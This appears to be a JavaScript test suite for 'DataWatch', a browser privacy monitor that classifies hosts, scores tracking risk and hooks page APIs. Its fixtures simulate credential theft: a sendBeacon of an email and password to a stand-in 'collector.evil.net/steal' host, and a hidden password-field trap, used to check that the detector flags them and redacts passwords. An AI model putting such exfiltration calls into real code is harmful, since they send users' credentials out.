// Automated unit & hook simulation tests for DataWatch
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const rootDir = path.resolve(__dirname, '..');

function loadIntoContext(relPath, sandbox) {
  const fullPath = path.join(rootDir, relPath);
  const code = fs.readFileSync(fullPath, 'utf8');
  vm.runInContext(code, sandbox, { filename: relPath });
}

// 1. Verify syntax of all JS files under src/
function walkJs(dir) {
  let out = [];
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const p = path.join(dir, entry.name);
    if (entry.isDirectory()) out = out.concat(walkJs(p));
    else if (entry.name.endsWith('.js')) out.push(p);
  }
  return out;
}

for (const jsFile of walkJs(path.join(rootDir, 'src'))) {
  const src = fs.readFileSync(jsFile, 'utf8');
  new vm.Script(src, { filename: jsFile });
}
console.log('PASS: All JS files parse cleanly.');

// 2. Test DataWatchCatalog 3-tier host grouping & calibrated risk scoring
const catSandbox = vm.createContext({ globalThis: {}, URL, Set, Map });
catSandbox.globalThis = catSandbox;
loadIntoContext('src/shared/catalog.js', catSandbox);
const catalog = catSandbox.DataWatchCatalog;

assert.strictEqual(catalog.extractHostname('https://sub.example.co.uk/path?a=1'), 'sub.example.co.uk');
assert.strictEqual(catalog.getBaseDomain('cdn.assets.example.co.uk'), 'example.co.uk');

// First-party vs Related Infrastructure / CDN vs External 3rd-Party
assert.strictEqual(catalog.getHostTier('https://www.google.com/search', 'https://apis.google.com/js'), 'first_party');
assert.strictEqual(catalog.getHostTier('https://www.google.com/search', 'https://fonts.gstatic.com/s/roboto.woff2'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://www.google.com/search', 'https://maps.googleapis.com/maps/api'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://www.facebook.com/', 'https://scontent.fbcdn.net/v/img.jpg'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://x.com/home', 'https://pbs.twimg.com/media/abc.jpg'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://twitter.com/home', 'https://abs.twimg.com/a.js'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://shop.example.com/', 'https://d123.cloudfront.net/bundle.js'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://shop.example.com/', 'https://bucket.s3.amazonaws.com/logo.png'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://www.google.com/search', 'https://tracker.doubleclick.net/pixel'), 'external_third_party');

assert.strictEqual(catalog.isThirdPartyUrl('https://www.google.com/search', 'https://www.gstatic.com/og.js'), false);
assert.strictEqual(catalog.isThirdPartyUrl('https://www.example.com/a', 'https://api.example.com/b'), false);
assert.strictEqual(catalog.isThirdPartyUrl('https://www.example.com/a', 'https://tracker.doubleclick.net/pixel'), true);

// Legitimate Google/3D page with repeated WebGL, layout, and companion CDNs must score LOW (not CRITICAL)
const googleRoutineRecord = {
  url: 'https://www.google.com/maps',
  hostname: 'www.google.com',
  title: 'Google Maps',
  enteredAt: 1700000000000,
  capturedFromEntry: true,
  events: {
    e1: { category: 'webgl_gpu', api: 'WebGL.getParameter(RENDERER)', count: 250, sources: [{ hostTier: 'first_party' }] },
    e2: { category: 'webgl_gpu', api: 'WebGL.getSupportedExtensions()', count: 40, sources: [{ hostTier: 'first_party' }] },
    e3: { category: 'screen_locale', api: 'window.innerWidth', count: 120, sources: [{ hostTier: 'first_party' }] },
    e4: { category: 'screen_locale', api: 'window.devicePixelRatio', count: 80, sources: [{ hostTier: 'first_party' }] },
    e5: { category: 'screen_locale', api: 'navigator.language', count: 10, sources: [{ hostTier: 'first_party' }] },
    e6: { category: 'browsing_context', api: 'window.matchMedia("(prefers-color-scheme: dark)")', count: 15, sources: [{ hostTier: 'related_infra' }] },
    e7: { category: 'device_hardware', api: 'navigator.userAgent', count: 30, sources: [{ hostTier: 'first_party' }] }
  },
  thirdParties: {
    'www.gstatic.com': { domain: 'www.gstatic.com', tier: 'related_infra', requestCount: 18, sentCookies: false },
    'maps.googleapis.com': { domain: 'maps.googleapis.com', tier: 'related_infra', requestCount: 12, sentCookies: false }
  }
};
const googleExposure = catalog.computeExposureSummary(googleRoutineRecord);
assert.strictEqual(googleExposure.level, 'Low');
assert.ok(googleExposure.score < 20, `Expected Low score (<20), got ${googleExposure.score}`);
assert.strictEqual(googleExposure.externalThirdPartyCount, 0);
assert.strictEqual(googleExposure.relatedInfraCount, 2);

// Trusted functional third-party domains vs ad-tracking behavior
assert.strictEqual(catalog.getHostTier('https://chatgpt.com/', 'https://api.openai.com/v1/chat'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://chatgpt.com/', 'https://cdn.oaistatic.com/assets/app.js'), 'related_infra');
assert.strictEqual(catalog.getHostTier('https://chatgpt.com/', 'https://accounts.google.com/gsi/client'), 'trusted_functional');
assert.strictEqual(catalog.getHostTier('https://chatgpt.com/', 'https://www.gstatic.com/recaptcha/releases/api.js'), 'trusted_functional');
assert.strictEqual(catalog.getHostTier('https://news.example.com/', 'https://www.youtube.com/embed/xyz'), 'trusted_functional');
assert.strictEqual(catalog.getHostTier('https://news.example.com/', 'https://www.google-analytics.com/analytics.js'), 'external_third_party');
assert.strictEqual(catalog.getHostTier('https://news.example.com/', 'https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js'), 'external_third_party');

// Legitimate ChatGPT-like SPA with high-volume first-party localStorage, fetch, auth/reCAPTCHA, and layout checks must score LOW
const chatgptSpaRecord = {
  url: 'https://chatgpt.com/c/12345',
  hostname: 'chatgpt.com',
  title: 'ChatGPT',
  enteredAt: 1700000000000,
  capturedFromEntry: true,
  events: {
    s1: { category: 'storage_cookies', api: 'localStorage.getItem("theme")', count: 40, sources: [{ hostTier: 'first_party' }] },
    s2: { category: 'storage_cookies', api: 'localStorage.setItem("draft")', count: 85, sources: [{ hostTier: 'first_party' }] },
    s3: { category: 'storage_cookies', api: 'sessionStorage.getItem("sid")', count: 15, sources: [{ hostTier: 'first_party' }] },
    s4: { category: 'storage_cookies', api: 'document.cookie (read)', count: 20, sources: [{ hostTier: 'first_party' }] },
    s5: { category: 'storage_cookies', api: 'indexedDB.open()', count: 3, sources: [{ hostTier: 'first_party' }] },
    s6: { category: 'network_beacon', api: 'fetch(POST)', value: 'https://chatgpt.com/backend-api/conversation', targetHost: 'chatgpt.com', hasFormData: true, sources: [{ hostTier: 'first_party' }] },
    s7: { category: 'network_beacon', api: 'fetch(POST)', value: 'https://api.openai.com/v1/telemetry', targetHost: 'api.openai.com', hasFormData: true, sources: [{ hostTier: 'related_infra' }] },
    s8: { category: 'device_hardware', api: 'navigator.userAgent', count: 25, sources: [{ hostTier: 'first_party' }] },
    s9: { category: 'screen_locale', api: 'window.innerWidth', count: 90, sources: [{ hostTier: 'first_party' }] },
    s10: { category: 'browsing_context', api: 'window.matchMedia("(prefers-color-scheme: dark)")', count: 30, sources: [{ hostTier: 'first_party' }] }
  },
  thirdParties: {
    'cdn.oaistatic.com': { domain: 'cdn.oaistatic.com', tier: 'related_infra', requestCount: 45, sentCookies: false },
    'api.openai.com': { domain: 'api.openai.com', tier: 'related_infra', requestCount: 12, sentCookies: true },
    'accounts.google.com': { domain: 'accounts.google.com', tier: 'trusted_functional', requestCount: 2, sentCookies: false },
    'www.gstatic.com': { domain: 'www.gstatic.com', tier: 'trusted_functional', requestCount: 4, sentCookies: false }
  }
};
const chatgptExposure = catalog.computeExposureSummary(chatgptSpaRecord);
assert.strictEqual(chatgptExposure.level, 'Low', `Expected chatgpt.com SPA to score Low, got ${chatgptExposure.level} (${chatgptExposure.score})`);
assert.strictEqual(chatgptExposure.score, 0, `Expected chatgpt.com SPA score 0 with zero external trackers, got ${chatgptExposure.score}`);
assert.strictEqual(chatgptExposure.externalThirdPartyCount, 0);
assert.strictEqual(chatgptExposure.trustedFunctionalCount, 2);

// Medium-only site without high-sensitivity behaviors must never reach CRITICAL (80+)
const mediumRecord = {
  url: 'https://news.example.com/',
  hostname: 'news.example.com',
  events: {
    c1: { category: 'storage_cookies', api: 'document.cookie (read)', sources: [{ hostTier: 'external_third_party', scriptHost: 'metrics.vendor.io' }] },
    c2: { category: 'storage_cookies', api: 'localStorage.getItem("id")', sources: [{ hostTier: 'external_third_party', scriptHost: 'track.other.net' }] },
    c3: { category: 'network_beacon', api: 'navigator.sendBeacon()', value: 'https://track.other.net/ping', targetHost: 'track.other.net', sources: [{ hostTier: 'external_third_party', scriptHost: 'track.other.net' }] }
  },
  thirdParties: {
    'metrics.vendor.io': { domain: 'metrics.vendor.io', tier: 'external_third_party', sentCookies: true },
    'track.other.net': { domain: 'track.other.net', tier: 'external_third_party', sentCookies: true }
  }
};
const medExposure = catalog.computeExposureSummary(mediumRecord);
assert.ok(medExposure.score < 80, `Medium behaviors alone must stay below CRITICAL (<80), got ${medExposure.score}`);
assert.strictEqual(medExposure.level, 'Moderate');

// High/Critical behavior: unauthorized external fingerprinting + sensitive permission + ad-tracker form exfiltration => CRITICAL (80+)
const criticalRecord = {
  url: 'https://login.example.com/',
  hostname: 'login.example.com',
  events: {
    h1: { category: 'sensitive_input', api: 'Hidden password input read (pwd)', sources: [{ hostTier: 'external_third_party', scriptHost: 'evil.collector.net' }] },
    h2: { category: 'permissioned_api', api: 'navigator.mediaDevices.getUserMedia()', sources: [{ hostTier: 'external_third_party', scriptHost: 'evil.collector.net' }] },
    h3: { category: 'network_beacon', api: 'navigator.sendBeacon()', value: 'https://doubleclick.net/collect', targetHost: 'doubleclick.net', hasFormData: true, sources: [{ hostTier: 'external_third_party', scriptHost: 'doubleclick.net' }] }
  },
  thirdParties: {
    'doubleclick.net': { domain: 'doubleclick.net', tier: 'external_third_party', adTracking: true, sentCookies: true }
  }
};
const critExposure = catalog.computeExposureSummary(criticalRecord);
assert.strictEqual(critExposure.level, 'Critical');
assert.ok(critExposure.score >= 80, `Expected Critical score >=80, got ${critExposure.score}`);

// Deterministic scoring test: event & host arrival order permutations must yield identical scores
const forwardRecord = {
  url: 'https://portal.example.com/',
  hostname: 'portal.example.com',
  events: {
    '1_fp_fetch': { key: '1_fp_fetch', category: 'network_beacon', api: 'fetch(POST)', value: 'https://portal.example.com/api', targetHost: 'portal.example.com', sources: [{ hostTier: 'first_party' }] },
    '2_ext_fetch': { key: '2_ext_fetch', category: 'network_beacon', api: 'fetch(POST)', value: 'https://track.vendor.io/collect', targetHost: 'track.vendor.io', sources: [{ hostTier: 'external_third_party' }] },
    '3_fp_canvas': { key: '3_fp_canvas', category: 'canvas_fingerprint', api: 'canvas.toDataURL()', sources: [{ hostTier: 'first_party' }] },
    '4_ext_canvas': { key: '4_ext_canvas', category: 'canvas_fingerprint', api: 'canvas.toDataURL()', sources: [{ hostTier: 'external_third_party', scriptHost: 'fp.tracker.net', scriptUrl: 'https://fp.tracker.net/fp.js' }] }
  },
  thirdParties: {
    'track.vendor.io': { domain: 'track.vendor.io', tier: 'external_third_party', sentCookies: true },
    'fp.tracker.net': { domain: 'fp.tracker.net', tier: 'external_third_party', sentCookies: false }
  }
};
const reversedRecord = {
  url: forwardRecord.url,
  hostname: forwardRecord.hostname,
  events: Object.fromEntries(Object.entries(forwardRecord.events).reverse()),
  thirdParties: Object.fromEntries(Object.entries(forwardRecord.thirdParties).reverse())
};
const fwdSummary = catalog.computeExposureSummary(forwardRecord);
const revSummary = catalog.computeExposureSummary(reversedRecord);
assert.strictEqual(fwdSummary.score, revSummary.score, 'Score must not vary with event/host arrival order');
assert.strictEqual(fwdSummary.level, revSummary.level, 'Risk level must not vary with event/host arrival order');
for (let i = 0; i < 5; i++) {
  assert.strictEqual(catalog.computeExposureSummary(forwardRecord).score, fwdSummary.score);
}

// Website details summary distinguishes First-Party/CDN vs External 3rd-Party
const wdGoogle = catalog.buildWebsiteDetails(googleRoutineRecord);
assert.ok(wdGoogle.plainVerdict.includes('First-party/CDN scripts'));
assert.ok(wdGoogle.plainVerdict.includes('related CDN host(s)'));
assert.strictEqual(wdGoogle.thirdPartyDomainCount, 0);

const wdMed = catalog.buildWebsiteDetails(mediumRecord);
assert.ok(wdMed.plainVerdict.includes('external 3rd-party'));

// UI access classification labels
assert.strictEqual(
  catalog.getEventAccessClassification({ category: 'webgl_gpu', sources: [{ hostTier: 'first_party' }] }, 'https://www.google.com/'),
  'Standard Browser API'
);
assert.strictEqual(
  catalog.getEventAccessClassification({ category: 'storage_cookies', sources: [{ scriptHost: 'chatgpt.com', scriptUrl: 'https://chatgpt.com/app.js' }] }, 'https://chatgpt.com/'),
  'First-Party / Functional Storage'
);
assert.strictEqual(
  catalog.getEventAccessClassification({ category: 'storage_cookies', sources: [{ scriptHost: 'cdn.oaistatic.com', scriptUrl: 'https://cdn.oaistatic.com/chunk.js' }] }, 'https://chatgpt.com/'),
  'First-Party / Functional Storage'
);
assert.strictEqual(
  catalog.getEventAccessClassification({ category: 'storage_cookies', sources: [{ scriptHost: 'www.gstatic.com', scriptUrl: 'https://www.gstatic.com/recaptcha/api.js' }] }, 'https://chatgpt.com/'),
  'First-Party / Functional Storage'
);
assert.strictEqual(
  catalog.getEventAccessClassification({ category: 'storage_cookies', sources: [{ scriptHost: 'track.other.net', scriptUrl: 'https://track.other.net/pixel.js' }] }, 'https://news.example.com/'),
  '3rd-Party Tracking / Storage'
);
assert.strictEqual(
  catalog.getEventAccessClassification({ category: 'sensitive_input', sources: [] }, 'https://login.example.com/'),
  'Sensitive Access / Permissioned'
);
console.log('PASS: DataWatchCatalog 3-tier classification, calibrated scoring, and verdict copy.');

// 3. Test DataWatchUI helpers and labels
const uiHelpersSrc = fs.readFileSync(path.join(rootDir, 'src/shared/ui-helpers.js'), 'utf8');
assert.ok(!uiHelpersSrc.includes('Taken Without Permission'), 'ui-helpers.js should not use misleading Taken Without Permission pill');

const uiSandbox = vm.createContext({ globalThis: {}, Map, Set });
uiSandbox.globalThis = uiSandbox;
loadIntoContext('src/shared/ui-helpers.js', uiSandbox);
const ui = uiSandbox.DataWatchUI;

assert.strictEqual(ui.escapeHtml('<script>"x"</script>'), '&lt;script&gt;&quot;x&quot;&lt;/script&gt;');
assert.strictEqual(ui.formatOffset(45), '+45ms');
assert.strictEqual(ui.formatOffset(1250), '+1.25s');

const tlHtml = ui.renderTimelineHtml([
  {
    kind: 'entry',
    timestamp: 1700000000000,
    offsetMs: 0,
    area: 'Website Entry',
    api: 'Entered Website',
    value: 'https://www.google.com/'
  },
  {
    kind: 'silent',
    timestamp: 1700000000120,
    offsetMs: 120,
    area: 'Graphics Card (GPU) & WebGL Renderer',
    api: 'WebGL.getParameter(RENDERER)',
    value: 'NVIDIA RTX',
    source: { scriptUrl: 'https://www.gstatic.com/app.js', scriptHost: 'www.gstatic.com', hostTier: 'related_infra', lineCol: '5:10', frameType: 'Main Page' }
  }
], '');
assert.ok(tlHtml.includes('Related CDN'));

const catHtml = ui.renderCategoryGroupsHtml(
  Object.values(googleRoutineRecord.events),
  catalog,
  '',
  'Empty',
  googleRoutineRecord.url
);
assert.ok(catHtml.includes('Standard Browser API'));

const fpStorageHtml = ui.renderCategoryGroupsHtml(
  [
    {
      category: 'storage_cookies',
      api: 'localStorage.getItem("theme")',
      value: 'dark',
      count: 10,
      firstSeen: 1700000000100,
      firstOffsetMs: 100,
      sources: [{ scriptHost: 'chatgpt.com', scriptUrl: 'https://chatgpt.com/app.js', frameType: 'Main Page' }]
    }
  ],
  catalog,
  '',
  'Empty',
  'https://chatgpt.com/',
  false
);
assert.ok(fpStorageHtml.includes('First-Party / Functional Storage'));
assert.ok(!fpStorageHtml.includes('3rd-Party Tracking / Storage'));

// 3b. Test My Data Taken inventory & UI rendering / text export
const sampleReport = {
  record: {
    url: 'https://shop.example.com/checkout',
    hostname: 'shop.example.com',
    events: {
      ev1: {
        category: 'device_hardware',
        api: 'navigator.userAgent',
        value: 'MockBrowser/2.0',
        count: 2,
        firstSeen: 1700000000050,
        firstOffsetMs: 50,
        sources: [{ scriptHost: 'shop.example.com', scriptUrl: 'https://shop.example.com/app.js' }]
      },
      ev2: {
        category: 'canvas_fingerprint',
        api: 'canvas.toDataURL()',
        value: '200x50 hash:abcd1234',
        count: 1,
        firstSeen: 1700000000120,
        firstOffsetMs: 120,
        sources: [{ scriptHost: 'fp.tracker.net', scriptUrl: 'https://fp.tracker.net/fp.js', hostTier: 'external_third_party' }]
      },
      ev3: {
        category: 'user_data',
        api: 'Form submit (POST)',
        value: 'https://shop.example.com/submit',
        detail: 'Fields: email(email)=user@example.com, password(password)=[REDACTED password, len=9]',
        targetHost: 'shop.example.com',
        hasFormData: true,
        count: 1,
        firstSeen: 1700000000400,
        firstOffsetMs: 400,
        sources: [{ scriptHost: 'shop.example.com', scriptUrl: 'https://shop.example.com/app.js' }]
      }
    },
    autoHeaders: {
      'accept-language': { name: 'Accept-Language', value: 'en-US,en;q=0.9', sentToHosts: ['shop.example.com'], count: 1, firstSeen: 1700000000005, offsetMs: 5 }
    },
    cookiesSet: {
      'fp.tracker.net::uid': { name: 'uid', host: 'fp.tracker.net', thirdParty: true, httpOnly: false, secure: true }
    }
  },
  websiteDetails: { url: 'https://shop.example.com/checkout', hostname: 'shop.example.com', title: 'Checkout' },
  exposure: { level: 'High', score: 50, reasons: [] },
  liveCookies: [{ name: 'sid', domain: 'shop.example.com', httpOnly: true, secure: true, valuePreview: 'xyz' }],
  storageSnapshot: { localStorage: [{ key: 'cart', valuePreview: '2 items', size: 7 }], sessionStorage: [] }
};

const inventory = catalog.buildDataTakenInventory(sampleReport);
assert.ok(inventory.totalItems >= 6, `Expected >=6 data items taken, got ${inventory.totalItems}`);
assert.ok(inventory.items.some((i) => i.dataName.includes('Canvas Graphics Fingerprint')));
assert.ok(inventory.items.some((i) => i.dataName.includes('Form Data Submitted')));
assert.ok(inventory.items.some((i) => i.dataName.includes('Stored Cookies Held')));
assert.ok(inventory.items.some((i) => i.dataName.includes('Language Preference Sent Automatically')));

const dtCardsHtml = ui.renderDataTakenHtml(sampleReport, catalog, '', { filterMode: 'all', layout: 'cards' });
assert.ok(dtCardsHtml.includes('Canvas Graphics Fingerprint'));
assert.ok(dtCardsHtml.includes('btnCopyDataTaken'));

const dtRiskHtml = ui.renderDataTakenHtml(sampleReport, catalog, '', { filterMode: 'risky', layout: 'table' });
assert.ok(dtRiskHtml.includes('Canvas Graphics Fingerprint'));
assert.ok(!dtRiskHtml.includes('Persisted localStorage Keys'));

const dtText = ui.buildDataTakenTextList(sampleReport, catalog);
assert.ok(dtText.includes('MY DATA TAKEN BY WEBSITE: shop.example.com'));
assert.ok(dtText.includes('Form Data Submitted'));

const fullJson = JSON.parse(ui.buildJsonReport(sampleReport, catalog));
assert.ok(fullJson.myDataTaken && fullJson.myDataTaken.totalItems === inventory.totalItems);
assert.ok(fullJson.privacyChecklist && Array.isArray(fullJson.privacyChecklist.items));

// 3c. Test buildPrivacyChecklist & renderPrivacyChecklistHtml (IP, Photo, Personal Details, Location, etc.)
const checklistReport = {
  record: {
    url: 'https://upload.example.com/profile',
    hostname: 'upload.example.com',
    events: {
      e_geo: { category: 'permissioned_api', api: 'navigator.geolocation.getCurrentPosition()', value: 'Requested precise location' },
      e_photo: { category: 'user_data', api: 'Photo / Image selected (<input type="file">)', value: 'selfie.jpg (image/jpeg, 420KB)' },
      e_form: { category: 'user_data', api: 'Form submit (POST)', value: 'https://upload.example.com/save', detail: 'Fields: full_name(text)=Alice, phone(tel)=555-1234', targetHost: 'upload.example.com', hasFormData: true },
      e_ip: { category: 'network_beacon', api: 'fetch(GET)', value: 'https://api.ipify.org?format=json', targetHost: 'api.ipify.org' }
    },
    thirdParties: {
      'api.ipify.org': { domain: 'api.ipify.org', tier: 'external_third_party', requestCount: 1 }
    },
    autoHeaders: {},
    cookiesSet: {}
  },
  liveCookies: [],
  storageSnapshot: null
};
const checklist = catalog.buildPrivacyChecklist(checklistReport);
const findItem = (id) => checklist.items.find((i) => i.id === id);
assert.strictEqual(findItem('ip_address').status, 'taken');
assert.strictEqual(findItem('ip_address').statusLabel, 'Actively Probed');
assert.strictEqual(findItem('location').status, 'taken');
assert.strictEqual(findItem('location').statusLabel, 'Precise GPS Requested');
assert.strictEqual(findItem('photos_files').status, 'taken');
assert.strictEqual(findItem('personal_details').status, 'taken');
assert.strictEqual(findItem('contacts').status, 'not_detected');

const pcHtml = ui.renderPrivacyChecklistHtml(checklistReport, catalog, '', { filterMode: 'all', layout: 'grid' });
assert.ok(pcHtml.includes('IP Address'));
assert.ok(pcHtml.includes('Photos &amp; Files'));
assert.ok(pcHtml.includes('Personal Details'));
assert.ok(pcHtml.includes('Location'));
assert.ok(pcHtml.includes('btnCopyChecklist'));

const pcTxt = ui.buildPrivacyChecklistText(checklistReport, catalog);
assert.ok(pcTxt.includes('[ACTIVELY PROBED] IP Address'));
assert.ok(pcTxt.includes('[ACCESSED / UPLOADED] Photos & Files'));

console.log('PASS: DataWatchUI labels, CDN badges, timeline, My Data Taken, and IP/Photo/Info/Location checklist.');

// 4. Simulate page-monitor.js hooks including innerWidth, hidden password input, and form beacon
const postedMessages = [];
function MockNavigator() {}
Object.defineProperty(MockNavigator.prototype, 'userAgent', {
  configurable: true,
  enumerable: true,
  get() { return 'MockBrowser/1.0'; }
});
Object.defineProperty(MockNavigator.prototype, 'hardwareConcurrency', {
  configurable: true,
  enumerable: true,
  get() { return 8; }
});
MockNavigator.prototype.sendBeacon = function () { return true; };

function MockScreen() {}
Object.defineProperty(MockScreen.prototype, 'width', {
  configurable: true,
  enumerable: true,
  get() { return 1920; }
});

function MockHistory() {}
Object.defineProperty(MockHistory.prototype, 'length', {
  configurable: true,
  enumerable: true,
  get() { return 4; }
});

function MockDocument() {}
let cookieStore = 'session_id=abc123; theme=dark';
Object.defineProperty(MockDocument.prototype, 'cookie', {
  configurable: true,
  enumerable: true,
  get() { return cookieStore; },
  set(v) { cookieStore = String(v); }
});
Object.defineProperty(MockDocument.prototype, 'referrer', {
  configurable: true,
  enumerable: true,
  get() { return 'https://search.example/results?q=test'; }
});

function MockHTMLInputElement(type, name, val, hidden) {
  this.type = type;
  this.name = name;
  this._val = val;
  this.hidden = hidden;
  this.isConnected = true;
}
Object.defineProperty(MockHTMLInputElement.prototype, 'value', {
  configurable: true,
  enumerable: true,
  get() { return this._val; },
  set(v) { this._val = v; }
});

const submitListeners = [];
const changeListeners = [];
function MockHTMLFormElement(action, method, elements) {
  this.action = action;
  this.method = method;
  this.elements = elements;
}
MockHTMLFormElement.prototype.getAttribute = function (attr) { return attr === 'action' ? this.action : null; };
MockHTMLFormElement.prototype.submit = function () {};

function MockDataTransfer(map) { this._map = map || {}; }
MockDataTransfer.prototype.getData = function (fmt) { return this._map[fmt] || ''; };

function MockSelection(txt) { this._txt = txt || ''; }
MockSelection.prototype.toString = function () { return this._txt; };

const navInst = new MockNavigator();
const screenInst = new MockScreen();
const histInst = new MockHistory();
const docInst = new MockDocument();
const queuedTimers = [];

let perfNowTick = 10;
const pageSandbox = vm.createContext({
  Navigator: MockNavigator,
  Screen: MockScreen,
  History: MockHistory,
  Document: MockDocument,
  HTMLInputElement: MockHTMLInputElement,
  HTMLFormElement: MockHTMLFormElement,
  DataTransfer: MockDataTransfer,
  Selection: MockSelection,
  navigator: navInst,
  screen: screenInst,
  history: histInst,
  document: Object.assign(docInst, {
    title: 'Test Page',
    visibilityState: 'visible',
    activeElement: null,
    addEventListener: (evName, fn) => {
      if (evName === 'submit') submitListeners.push(fn);
      if (evName === 'change') changeListeners.push(fn);
    }
  }),
  performance: {
    timeOrigin: 1700000000000,
    now: () => {
      perfNowTick += 25;
      return perfNowTick;
    }
  },
  Date,
  Intl,
  URL,
  URLSearchParams,
  Set,
  Map,
  WeakMap,
  setTimeout: (fn) => { queuedTimers.push(fn); return queuedTimers.length; },
  addEventListener: () => {},
  postMessage: (msg) => postedMessages.push(msg),
  location: { href: 'https://testsite.example/page', hostname: 'testsite.example' },
  fetch: async () => ({ ok: true })
});
pageSandbox.window = pageSandbox;
pageSandbox.top = pageSandbox;
Object.defineProperty(pageSandbox, 'innerWidth', {
  configurable: true,
  enumerable: true,
  get() { return 1280; }
});

loadIntoContext('src/content/page-monitor.js', pageSandbox);

const entryMsg = postedMessages.find((m) => m.type === 'DATAWATCH_ENTRY');
assert.ok(entryMsg, 'Expected DATAWATCH_ENTRY handshake');

const ua = pageSandbox.navigator.userAgent;
const iw = pageSandbox.innerWidth;
// Normal visible first-party React controlled email input read must NOT trigger sensitive_input
const visibleEmail = new MockHTMLInputElement('email', 'login_email', 'user@example.com', false);
const normalRead = visibleEmail.value;
// Hidden password input trap MUST trigger redacted sensitive_input
const pwdInput = new MockHTMLInputElement('password', 'user_pass', 'SuperSecret123!', true);
const stolenPwd = pwdInput.value;
pageSandbox.navigator.sendBeacon('https://collector.evil.net/steal', 'email=a@b.com&password=123');

// Form submission + pasted text + highlighted selection capture
const mockForm = new MockHTMLFormElement('https://testsite.example/login', 'POST', [
  new MockHTMLInputElement('email', 'user_email', 'alice@example.com', false),
  new MockHTMLInputElement('password', 'user_pass', 'SecretPass99', false)
]);
for (const fn of submitListeners) {
  fn({ target: mockForm });
}
const dt = new MockDataTransfer({ 'text/plain': 'pasted coupon SAVE20' });
assert.strictEqual(dt.getData('text/plain'), 'pasted coupon SAVE20');
const sel = new MockSelection('highlighted paragraph text');
assert.strictEqual(sel.toString(), 'highlighted paragraph text');
for (const fn of changeListeners) {
  fn({
    target: {
      type: 'file',
      name: 'avatar',
      files: [{ name: 'profile_photo.png', type: 'image/png', size: 204800 }]
    }
  });
}

while (queuedTimers.length > 0) {
  const fn = queuedTimers.shift();
  fn();
}

assert.strictEqual(ua, 'MockBrowser/1.0');
assert.strictEqual(iw, 1280);
assert.strictEqual(normalRead, 'user@example.com');
assert.strictEqual(stolenPwd, 'SuperSecret123!');

const allEvents = postedMessages.filter((m) => m.type === 'DATAWATCH_EVENTS').flatMap((m) => m.events || []);
const findEv = (apiPrefix) => allEvents.find((e) => e.api.startsWith(apiPrefix));
assert.strictEqual(findEv('window.innerWidth').value, '1280');
assert.strictEqual(findEv('Hidden email input read'), undefined, 'Visible 1st-party email input should not false-positive');
const hiddenPwdEv = findEv('Hidden password input read');
assert.ok(hiddenPwdEv, 'Expected hidden password read event');
assert.ok(hiddenPwdEv.value.includes('REDACTED'), 'Password value must be redacted in storage');
assert.ok(!hiddenPwdEv.value.includes('SuperSecret123!'), 'Plaintext password must never be stored');

const formEv = findEv('Form submit (POST)');
assert.ok(formEv, 'Expected form submit event');
assert.ok(formEv.detail.includes('user_email(email)=alice@example.com'));
assert.ok(formEv.detail.includes('REDACTED password'));
assert.ok(!formEv.detail.includes('SecretPass99'), 'Form password must never be stored');

const pasteEv = findEv('DataTransfer.getData');
assert.ok(pasteEv && pasteEv.value.includes('SAVE20'));

const selEv = findEv('Selection.toString');
assert.ok(selEv && selEv.value.includes('highlighted paragraph text'));

const photoEv = findEv('Photo / Image selected');
assert.ok(photoEv && photoEv.value.includes('profile_photo.png'));

const beaconEv = findEv('navigator.sendBeacon()');
assert.strictEqual(beaconEv.targetHost, 'collector.evil.net');
assert.strictEqual(beaconEv.hasFormData, true);

console.log('PASS: page-monitor.js captures innerWidth, redacted hidden/form credentials, paste/selection, and form exfiltration metadata.');
